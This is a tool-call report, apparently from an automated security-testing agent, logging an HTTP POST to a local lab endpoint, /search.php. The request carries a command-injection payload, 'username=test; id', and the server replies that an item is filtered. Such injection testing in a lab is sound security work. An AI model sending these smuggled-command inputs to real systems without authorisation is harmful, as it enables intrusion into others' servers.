# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: search_cmdi_payload_3
- **Call ID**: 3EcKFGQc1LpLTUmSyri9dTrgXbS

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test; id
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (268 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 19
Content-Type: application/x-www-form-urlencoded

username=test%3B+id
[info] remote 127.0.0.1:8080 is open
[info] dns: 156ns, connect: 181.599µs, server: 4.552845ms, total: 5.400776ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:268] saved to /home/djx/yakit-projects/temp/http-request-1040756320.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-1601204619.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:38:31 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
